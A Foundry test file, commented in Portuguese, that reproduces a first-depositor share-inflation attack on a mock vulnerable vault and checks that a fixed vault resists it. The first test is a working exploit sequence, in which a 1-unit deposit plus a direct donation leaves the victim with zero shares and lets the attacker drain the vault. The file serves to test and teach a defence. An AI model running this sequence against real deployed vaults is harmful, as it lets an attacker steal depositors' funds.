// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import {Test, console2} from "forge-std/Test.sol";
import {MockERC20} from "../../src/mocks/MockERC20.sol";
import {MiniVaultVulnerable, MiniVaultFixed} from "../../src/protocol/MiniVault.sol";

/// @notice Inflação do primeiro depositor: o atacante deposita 1 unidade, "doa"
///         muito ao vault e o depositor seguinte recebe 0 cotas.
///         Roda com: forge test --match-contract VaultInflationTest -vvvv
contract VaultInflationTest is Test {
    MockERC20 token;
    MiniVaultVulnerable vuln;
    MiniVaultFixed fixedVault;

    address eve = makeAddr("eve");
    address victim = makeAddr("victim");

    uint256 constant DONATION = 10_000e18;
    uint256 constant VICTIM_DEPOSIT = 10_000e18;

    function setUp() public {
        token = new MockERC20("Token", "TKN");
        vuln = new MiniVaultVulnerable(token);
        fixedVault = new MiniVaultFixed(token);

        token.mint(eve, DONATION + 1);
        token.mint(victim, 2 * VICTIM_DEPOSIT);
        vm.startPrank(eve);
        token.approve(address(vuln), type(uint256).max);
        token.approve(address(fixedVault), type(uint256).max);
        vm.stopPrank();
        vm.startPrank(victim);
        token.approve(address(vuln), type(uint256).max);
        token.approve(address(fixedVault), type(uint256).max);
        vm.stopPrank();
    }

    function test_FirstDepositorInflationStealsFromVulnerableVault() public {
        vm.startPrank(eve);
        vuln.deposit(1, eve); // 1) 1 unidade = 1 cota
        token.transfer(address(vuln), DONATION); // 2) "doacao" direta infla o valor da cota
        vm.stopPrank();

        vm.prank(victim); // 3) a vitima deposita 10.000 e recebe 0 cotas (arredondamento)
        uint256 victimShares = vuln.deposit(VICTIM_DEPOSIT, victim);

        vm.prank(eve); // 4) o atacante resgata a unica cota e leva tudo
        vuln.redeem(1, eve, eve);

        console2.log("Cotas da vitima:", victimShares);
        console2.log("Saldo final do atacante:", token.balanceOf(eve));
        assertEq(victimShares, 0, "vitima recebeu 0 cotas");
        assertGt(token.balanceOf(eve), DONATION + 1, "o atacante lucrou com o deposito da vitima");
        assertEq(token.balanceOf(address(vuln)), 0, "o vault foi esvaziado");
    }

    function test_FixedVaultResistsInflation() public {
        vm.startPrank(eve);
        fixedVault.deposit(1, eve);
        token.transfer(address(fixedVault), DONATION);
        vm.stopPrank();

        vm.prank(victim);
        uint256 victimShares = fixedVault.deposit(VICTIM_DEPOSIT, victim);
        assertGt(victimShares, 0, "a vitima recebe cotas");

        uint256 eveShares = fixedVault.balanceOf(eve);
        vm.prank(eve);
        fixedVault.redeem(eveShares, eve, eve);
        assertLt(token.balanceOf(eve), DONATION + 1, "o atacante perdeu dinheiro na tentativa");

        vm.prank(victim);
        uint256 back = fixedVault.redeem(victimShares, victim, victim);
        assertGe(back, (VICTIM_DEPOSIT * 99) / 100, "a vitima recupera praticamente tudo");
    }

    function test_FixedVaultRejectsZeroShareDeposit() public {
        vm.prank(victim);
        vm.expectRevert(bytes("cotas zero"));
        fixedVault.deposit(0, victim);
    }
}
